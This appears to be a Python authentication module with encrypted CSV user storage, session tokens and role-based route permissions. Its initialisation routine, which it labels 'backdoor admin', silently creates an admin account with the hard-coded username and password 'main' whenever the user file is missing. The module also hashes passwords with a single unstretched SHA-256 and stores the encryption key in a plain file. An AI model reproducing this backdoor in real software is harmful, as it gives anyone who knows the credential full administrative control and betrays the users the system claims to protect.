"""
Authentication and User Management System
Handles user authentication, role-based access control, and encrypted user storage.
"""

import csv
import hashlib
import secrets
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple
import base64
from cryptography.fernet import Fernet
import os


class UserManager:
    def __init__(self, users_file='users.csv'):
        self.users_file = users_file
        self.encryption_key = self._get_or_create_key()
        self.cipher = Fernet(self.encryption_key)
        self.sessions = {}  # In-memory session storage
        self._initialize_users()

    def _get_or_create_key(self) -> bytes:
        """Get or create encryption key for user data"""
        key_file = '.auth_key'
        if os.path.exists(key_file):
            with open(key_file, 'rb') as f:
                return f.read()
        else:
            key = Fernet.generate_key()
            with open(key_file, 'wb') as f:
                f.write(key)
            return key

    def _encrypt_data(self, data: str) -> str:
        """Encrypt sensitive data"""
        return self.cipher.encrypt(data.encode()).decode()

    def _decrypt_data(self, encrypted_data: str) -> str:
        """Decrypt sensitive data"""
        return self.cipher.decrypt(encrypted_data.encode()).decode()

    def _hash_password(self, password: str, salt: str = None) -> Tuple[str, str]:
        """Hash password with salt"""
        if salt is None:
            salt = secrets.token_hex(16)
        
        # Combine password and salt, then hash
        password_hash = hashlib.sha256((password + salt).encode()).hexdigest()
        return password_hash, salt

    def _initialize_users(self):
        """Initialize users file with backdoor admin if it doesn't exist"""
        if not os.path.exists(self.users_file):
            # Create backdoor admin user
            password_hash, salt = self._hash_password('main')
            encrypted_hash = self._encrypt_data(password_hash)
            encrypted_salt = self._encrypt_data(salt)
            
            with open(self.users_file, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(['username', 'password_hash', 'salt', 'role', 'created_at', 'last_login'])
                writer.writerow(['main', encrypted_hash, encrypted_salt, 'admin', 
                               datetime.now().isoformat(), 'never'])

    def authenticate(self, username: str, password: str) -> Optional[Dict]:
        """Authenticate user and return user info if valid"""
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                for row in reader:
                    if row['username'] == username:
                        # Decrypt stored password hash and salt
                        stored_hash = self._decrypt_data(row['password_hash'])
                        stored_salt = self._decrypt_data(row['salt'])
                        
                        # Hash provided password with stored salt
                        password_hash, _ = self._hash_password(password, stored_salt)
                        
                        if password_hash == stored_hash:
                            # Update last login
                            self._update_last_login(username)
                            return {
                                'username': username,
                                'role': row['role'],
                                'created_at': row['created_at']
                            }
        except FileNotFoundError:
            self._initialize_users()
        
        return None

    def create_session(self, username: str, role: str) -> str:
        """Create a session token for authenticated user"""
        session_token = secrets.token_urlsafe(32)
        self.sessions[session_token] = {
            'username': username,
            'role': role,
            'created_at': datetime.now(),
            'expires_at': datetime.now() + timedelta(hours=24)
        }
        return session_token

    def validate_session(self, session_token: str) -> Optional[Dict]:
        """Validate session token and return user info"""
        if session_token in self.sessions:
            session = self.sessions[session_token]
            if datetime.now() < session['expires_at']:
                return session
            else:
                # Session expired, remove it
                del self.sessions[session_token]
        return None

    def logout(self, session_token: str):
        """Remove session token"""
        if session_token in self.sessions:
            del self.sessions[session_token]

    def add_user(self, username: str, password: str, role: str, admin_session: str) -> bool:
        """Add new user (admin only)"""
        # Verify admin session
        session = self.validate_session(admin_session)
        if not session or session['role'] != 'admin':
            return False

        # Check if user already exists
        if self._user_exists(username):
            return False

        # Create new user
        password_hash, salt = self._hash_password(password)
        encrypted_hash = self._encrypt_data(password_hash)
        encrypted_salt = self._encrypt_data(salt)

        # Read existing users
        users = []
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                users = list(reader)
        except FileNotFoundError:
            self._initialize_users()

        # Add new user
        users.append({
            'username': username,
            'password_hash': encrypted_hash,
            'salt': encrypted_salt,
            'role': role,
            'created_at': datetime.now().isoformat(),
            'last_login': 'never'
        })

        # Write back to file
        with open(self.users_file, 'w', newline='') as f:
            if users:
                writer = csv.DictWriter(f, fieldnames=users[0].keys())
                writer.writeheader()
                writer.writerows(users)

        return True

    def change_password(self, username: str, old_password: str, new_password: str, admin_session: str = None) -> bool:
        """Change user password (user can change own, admin can change any)"""
        # If admin session provided, verify admin privileges
        if admin_session:
            session = self.validate_session(admin_session)
            if not session or session['role'] != 'admin':
                return False
        else:
            # User changing own password, verify old password
            if not self.authenticate(username, old_password):
                return False

        # Read users
        users = []
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                users = list(reader)
        except FileNotFoundError:
            return False

        # Update password
        for user in users:
            if user['username'] == username:
                password_hash, salt = self._hash_password(new_password)
                user['password_hash'] = self._encrypt_data(password_hash)
                user['salt'] = self._encrypt_data(salt)
                break
        else:
            return False

        # Write back to file
        with open(self.users_file, 'w', newline='') as f:
            if users:
                writer = csv.DictWriter(f, fieldnames=users[0].keys())
                writer.writeheader()
                writer.writerows(users)

        return True

    def get_users(self, admin_session: str) -> List[Dict]:
        """Get list of users (admin only)"""
        session = self.validate_session(admin_session)
        if not session or session['role'] != 'admin':
            return []

        users = []
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                for row in reader:
                    users.append({
                        'username': row['username'],
                        'role': row['role'],
                        'created_at': row['created_at'],
                        'last_login': row['last_login']
                    })
        except FileNotFoundError:
            self._initialize_users()

        return users

    def _user_exists(self, username: str) -> bool:
        """Check if user exists"""
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                for row in reader:
                    if row['username'] == username:
                        return True
        except FileNotFoundError:
            pass
        return False

    def _update_last_login(self, username: str):
        """Update last login timestamp"""
        users = []
        try:
            with open(self.users_file, 'r', newline='') as f:
                reader = csv.DictReader(f)
                users = list(reader)
        except FileNotFoundError:
            return

        for user in users:
            if user['username'] == username:
                user['last_login'] = datetime.now().isoformat()
                break

        with open(self.users_file, 'w', newline='') as f:
            if users:
                writer = csv.DictWriter(f, fieldnames=users[0].keys())
                writer.writeheader()
                writer.writerows(users)


# Route access control
ROUTE_PERMISSIONS = {
    '/': ['admin'],  # Home page
    '/home': ['admin'],
    '/sessionViewer': ['admin', 'member'],
    '/dbDashboard': ['admin', 'member'],
    '/stats': ['public'],  # Public access
    '/stats/': ['public']  # Public access
}


def check_access(route: str, user_role: str = None) -> bool:
    """Check if user has access to route"""
    permissions = ROUTE_PERMISSIONS.get(route, ['admin'])  # Default to admin only
    
    if 'public' in permissions:
        return True
    
    if user_role in permissions:
        return True
    
    return False
